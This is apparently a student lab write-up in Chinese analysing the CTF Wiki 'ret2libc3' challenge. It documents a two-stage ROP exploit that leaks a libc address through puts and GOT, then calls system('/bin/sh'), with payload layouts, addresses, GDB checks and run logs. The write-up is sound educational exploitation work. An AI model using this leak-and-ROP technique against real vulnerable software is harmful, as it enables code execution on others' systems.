# ret2libc3 阶段 5 分析

本文记录课程实验 2A 阶段 5 的本地分析与复现。题目来自 CTF Wiki 基础 ROP
页面使用的 `ret2libc3`，与课件第 59-72 页一致。

**结论**：二进制中没有 `system()` 代码路径，也没有 `"/bin/sh"`。利用
`puts@plt(GOT['__libc_start_main'])` 泄漏运行时 libc 地址，计算 libc
基址后，再用第二阶段 ROP 调用 `system("/bin/sh")`。实际验证：连续 5 次
得到 `STAGE5_LIBC3_OK_42`；泄漏值与实际加载的 glibc 2.35 的
`__libc_start_main` 偏移一致。

## 1. 题目获取与校验

| 项目 | 内容 |
| --- | --- |
| 题目 | CTF Wiki 基础 ROP 示例 `ret2libc3` |
| 来源仓库 | <https://github.com/ctf-wiki/ctf-challenges> |
| 来源提交 | `18d67d158d0729fca20597723c763f475f7968cd`（master，2025-05-01） |
| 源文件路径 | `pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc3/` |
| 下载日期（UTC） | 2026-11-30 |

| 文件 | 大小 | SHA-256 | GitHub blob SHA-1 |
| --- | --- | --- | --- |
| `ret2libc3` | 9937 | `f3683777aae2eb2851f94abd00ebfb9def8eadaeac93fbafb06cbeb274003814` | `241c7eaf8db7639c58235fb248ab4960abb29e1e` |
| `libc.so`（题目附带） | 1786484 | `e57fa6bf382a5c8d20895a434317f3f6767e7f5b6485bc47970bd9a1cc5d471d` | `c1d0cb429746f34465d174dfb7a8fd02832a9775` |

本地文件位于 `cases/ret2libc3/target/`。上游未声明再分发许可，二进制和
附带的 libc 都不提交到仓库，`target/` 已在 `.gitignore` 中忽略。

获取与校验：

```bash
mkdir -p cases/ret2libc3/target
curl -L -o cases/ret2libc3/target/ret2libc3 \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc3/ret2libc3
curl -L -o cases/ret2libc3/target/libc.so \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc3/libc.so
chmod +x cases/ret2libc3/target/ret2libc3
sha256sum cases/ret2libc3/target/ret2libc3 cases/ret2libc3/target/libc.so
```

## 2. 文件、架构与实际 libc

题目二进制：

```text
ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked,
interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24,
BuildID[sha1]=c0ad441ebd58b907740c1919460c37bb99bb65df,
with debug_info, not stripped
```

**实际加载的 libc 与附带 libc 不同**：

| 项目 | 附带 `libc.so` | 本机实际加载 |
| --- | --- | --- |
| 路径 | `cases/ret2libc3/target/libc.so` | `/usr/lib/i386-linux-gnu/libc.so.6` |
| 版本 | Ubuntu GLIBC **2.23**-0ubuntu7 | Ubuntu GLIBC **2.35**-0ubuntu3.18 |
| `__libc_start_main` 偏移 | `0x18540` | `0x21560` |
| `system` 偏移 | `0x3ada0` | `0x48180` |
| `"/bin/sh"` 偏移 | `0x15b82b` | `0x1bd0d5` |
| 动态加载器 | — | `/usr/lib/i386-linux-gnu/ld-linux.so.2` |

运行 `./ret2libc3` 时，动态加载器从系统路径加载 libc 2.35，而不是同目录
下的 `libc.so`。因此用附带的 2.23 偏移计算 `system` 会得到错误地址；
本阶段的脚本默认通过 `/proc/<pid>/maps`（pwntools `process.libs()`）
读取**实际**加载的 libc 路径与偏移。

题目原始的运行环境可能使用 2.23（与附带 libc 匹配），但那需要匹配的
32 位加载器；本实验不替换宿主系统的 libc，而是在当前实际环境中完成
泄漏、基址计算和第二阶段调用。

## 3. 保护机制

`checksec`（pwntools 4.15.1）实际输出：

```text
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
Debuginfo:  Yes
```

| 保护 | 实际状态 | 对本题的影响 |
| --- | --- | --- |
| RELRO | Partial | GOT 仍可读；本题利用 `puts` 读取 GOT 中的地址。 |
| Stack Canary | 未启用 | 覆盖返回地址没有保护值检查。 |
| NX | 已启用 | 不执行栈/数据；使用 PLT/GOT 与已有代码。 |
| PIE | 未启用 | `main`、PLT、GOT 地址固定。 |
| ASLR | 系统开启 | libc 基址每次运行变化；必须先泄漏再计算地址。 |

## 4. 输入路径与偏移

关键源码（上游 `ret2libcGOT.c`）：

```c
int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf1[100];

    printf("No surprise anymore, system disappeard QQ.\n");
    printf("Can you find it !?");
    gets(buf1);

    return 0;
}
```

源码中的第一个 `printf` 带换行，GCC 将其优化为 `puts@plt`；第二个
`printf` 保留为 `printf@plt`。这不影响输入路径和偏移。

`main`（`0x08048618`）的关键反汇编：

```asm
08048618 <main>:
 ...
 8048683: 8d 44 24 1c           lea    eax,[esp+0x1c]
 8048687: 89 04 24              mov    DWORD PTR [esp],eax
 804868a: e8 b1 fd ff ff        call   8048440 <gets@plt>
 804868f: b8 00 00 00 00        mov    eax,0x0
 8048694: c9                    leave
 8048695: c3                    ret
```

偏移与前面各题相同：`s = ebp-0x6c`，返回地址在 `ebp+4`，
覆盖距离 `0x6c + 4 = 0x70`。GDB 实测：

```text
s(eax) = 0xffffd28c
ebp    = 0xffffd2f8
ebp-s  = 0x6c (108)
return address at 0xffffd2fc
```

## 5. 题目要素

| 要素 | 地址 | 说明 |
| --- | --- | --- |
| `puts@plt` | `0x08048460` | 用来输出 GOT 中的地址 |
| `gets@plt` | `0x08048440` | 第一次输入通道 |
| `GOT['__libc_start_main']` | `0x0804a024` | 启动时已解析的 libc 函数地址 |
| `_start` | `0x080484d0` | `puts` 返回后重新运行程序，进入第二阶段 |

二进制中没有 `"/bin/sh"`（`ELF.search(b"/bin/sh")` 为空），也没有
`system` 的调用路径。本题链利用的是 `puts@plt`、`gets@plt` 和
`__libc_start_main` 的 GOT 项；二进制还包含 `printf`、`time`、
`srand`、`rand`、`__isoc99_scanf` 等其它 PLT 项，但不需要。

### 5.1 PLT/GOT 与延迟绑定

- PLT 位于代码段，是可执行、不可写的跳转桩；GOT 位于数据段。
  本题是 Partial RELRO：`.got` 在重定位后只读，`.got.plt` 仍可写；
  本题读取的 `0x0804a024` 位于 `.got.plt`。
- 外部函数第一次被调用前，GOT 项指向 PLT/动态链接器的解析代码；解析后，
  GOT 项写入函数在 libc 中的真实运行时地址。
- `__libc_start_main` 在程序启动时已被调用，因此它的 GOT 项已经保存了
  运行时地址。`puts(GOT['__libc_start_main'])` 会把这个地址当作字符串
  输出，直到遇到 NUL 字节；前 4 字节就是 32 位地址。
- `puts@plt` 在 `main` 开头已经被调用（`0x08048672`，源码中的第一个
  `printf` 被优化为 `puts`），泄漏时已经解析；即使采用延迟绑定，读取
  `__libc_start_main` 的 GOT 也不受影响。

libc 基址：

```text
libc_base = leaked___libc_start_main - offset___libc_start_main
system    = libc_base + offset_system
binsh     = libc_base + offset_"/bin/sh"
```

## 6. 两阶段 ROP 链

### 6.1 第一阶段：泄漏

```text
'A' * 0x70
+ p32(puts@plt)                 0x08048460
+ p32(_start)                   0x080484d0   <- puts 的返回地址
+ p32(GOT['__libc_start_main']) 0x0804a024   <- puts 的参数
```

进入 `puts` 时，`[esp] = _start`（返回地址），`[esp+4] = GOT 地址`
（参数）。`puts` 输出 GOT 中的 4 字节地址，然后返回 `_start`；
`_start` 重新运行 libc 启动流程并再次进入 `main`，准备接收第二阶段输入。

### 6.2 第二阶段：system("/bin/sh")

```text
'A' * 0x70
+ p32(system_addr)   由 libc base + offset 计算
+ p32(0xdeadbeef)    占位返回地址
+ p32(binsh_addr)    由 libc base + "/bin/sh" 偏移计算
```

进入 `system` 时，`[esp] = 0xdeadbeef`（返回地址），
`[esp+4] = binsh_addr`（参数），即 `system("/bin/sh")`。

## 7. GDB 验证

在 `main` 的 `ret`（`0x08048695`）和 `puts@plt`（`0x08048460`）处断下：

```text
before ret: eip=0x8048695 esp=0xffffd2fc
first stack word = 0x8048460
at puts@plt: [esp]=0x80484d0 [esp+4]=0x804a024
GOT[__libc_start_main] = 0xf7da3560
0xf7d82000 ... r--p /usr/lib/i386-linux-gnu/libc.so.6
```

`GOT - libc 映射起始地址 = 0xf7da3560 - 0xf7d82000 = 0x21560`，
正好等于实际 libc 的 `__libc_start_main` 偏移，证明泄漏来源和基址计算
成立。对应脚本：`debug/check_leak.gdb`。

在 `_start` 重新进入 `main` 后，`debug/check_second.gdb` 在第二次
`gets` 处断下：

```text
second main gets: s=0xffffd1dc ebp=0xffffd248 ebp-s=0x6c (108)
return address at 0xffffd24c
```

第二次 `main` 的栈布局仍是 `0x6c/0x70`，与第二阶段 payload 一致。

## 8. 实际结果

一次运行日志：

```text
[*] puts@plt=0x8048460, GOT[__libc_start_main]=0x804a024, _start=0x80484d0
[*] 实际 libc：/usr/lib/i386-linux-gnu/libc.so.6
[*] 进程映射中的 libc base：0xf7cd3000
[*] 偏移：__libc_start_main=0x21560, system=0x48180, /bin/sh=0x1bd0d5
[*] 泄漏 __libc_start_main = 0xf7cf4560
[*] libc base = 0xf7cd3000
[*] system = 0xf7d1b180, /bin/sh = 0xf7e900d5
[+] 验证通过：system('/bin/sh') 执行了 echo STAGE5_LIBC3_OK_42
```

连续运行 5 次，5/5 通过；每次 ASLR 使 libc 基址不同，但泄漏和计算都能
正确跟随。显式指定 `--libc /usr/lib/i386-linux-gnu/libc.so.6` 也通过。

## 9. 失败与修正记录

1. **附带 libc 与实际 libc 不一致**：题目附带的 `libc.so` 是
   Ubuntu GLIBC 2.23（`__libc_start_main=0x18540`），本机实际加载的是
   2.35（`0x21560`）。最初如果按课件直接使用 `./libc.so` 的偏移，
   `libc_base` 会错位。处理：
   - `solve.py` 默认通过 `process.libs()` 读取实际加载的 libc；
   - 用 `process.libs()` 读取进程实际的 libc base，把
     `leaked - offset` 与它精确比较；不一致直接报错。若读不到实际
     base，再以页对齐检查作为兜底。
   - 实测 `--libc cases/ret2libc3/target/libc.so` 时，计算的 base
     （例如 `0xf7d74020`）与进程实际 base（例如 `0xf7d6b000`）
     不一致，脚本以非零状态退出；这验证了守卫有效，也说明了两个
     libc 不能混用。
2. **`_start` 重新运行 main**：第一阶段返回 `_start` 后，程序重新执行
   libc 启动流程并再次进入 `main`；在本环境（glibc 2.35）实测可用，
   第二次 `gets` 能正常读取第二阶段 payload。无需改为直接返回 `main`。
3. **泄漏读取**：`puts` 输出的前 4 字节是地址，脚本用 `recvn(4)` 读取；
   地址中可能含非打印字节，按字节处理，不按文本解析。

## 10. 限制与结论失效条件

- 必须使用与实际运行进程完全一致的 libc 文件计算偏移；题目附带的
  2.23 libc 不是本机实际加载的 libc，不能直接套用。
- 地址依赖 No PIE 与本题 PLT/GOT 布局；重新编译后 `puts@plt`、GOT 项和
  `_start` 可能改变。
- 泄漏假设 `puts` 输出地址的前 4 字节有效，且 GOT 项在泄漏时已解析。
  Full RELRO 会让 GOT 在启动时解析并只读，但本题只读 GOT，泄漏仍可
  进行；真正需要调整的是 GOT 项在泄漏时尚未解析（例如换用启动后才
  调用的函数），或目标不再提供可读的 GOT。
- ASLR 开启时每次基址不同；脚本先泄漏再计算，不依赖固定 libc 地址。
- 若没有可用的实际 libc 文件，可用泄漏出的低 12 位配合 libc 数据库
  识别版本，但本实验直接使用了本机 libc 文件。
- 获得的是题目进程的本地 shell，权限与启动题目进程的用户相同。

## 11. 干净环境的复现步骤

```bash
git clone https://github.com/zhangxiaopenpen/rop-2a-2026.git
cd rop-2a-2026

# 32 位运行库（如尚未安装）
sudo dpkg --add-architecture i386
sudo apt update
sudo apt install libc6:i386

python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt

mkdir -p cases/ret2libc3/target
curl -L -o cases/ret2libc3/target/ret2libc3 \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc3/ret2libc3
curl -L -o cases/ret2libc3/target/libc.so \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc3/libc.so
chmod +x cases/ret2libc3/target/ret2libc3
sha256sum cases/ret2libc3/target/ret2libc3 cases/ret2libc3/target/libc.so

python cases/ret2libc3/solve.py --check
```

脚本会自动读取当前进程实际加载的 libc；如果系统 libc 与实验环境不同，
以脚本打印的路径和偏移为准。

## 12. 验收对照

| 阶段 5 验收项 | 对应内容 |
| --- | --- |
| PLT/GOT 与延迟绑定 | 第 5.1 节 |
| 运行时地址与 libc 基址的关系 | 第 5、6 节 |
| 明确实际 libc 和加载器 | 第 2 节 |
| 地址来源与多阶段过程 | 第 6、8 节 |
| 验证结果 | 第 7、8 节 |
| 失败与限制 | 第 9、10 节 |
| Git 提交只包含阶段 5 相关文件 | 提交前检查暂存区 |

## 13. 提交记录

- 阶段 5 主体提交：`739dcbc`（新增分析文档、复现脚本、校验和、GDB 脚本与来源记录）。
- 后续文档修正提交：见 `git log --oneline -- cases/ret2libc3`。
- 远端分支：`origin/main`。

## 参考资料

- 课程课件《实验 2 讲解 2026.pdf》，第 59-72 页。
- CTF Wiki 基础 ROP：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>
- 题目仓库：<https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc3>
- 题目源码、附带 libc 与参考脚本来自上述仓库；实际 libc 路径/偏移由本机
  运行进程与 `/usr/lib/i386-linux-gnu/libc.so.6` 读取。
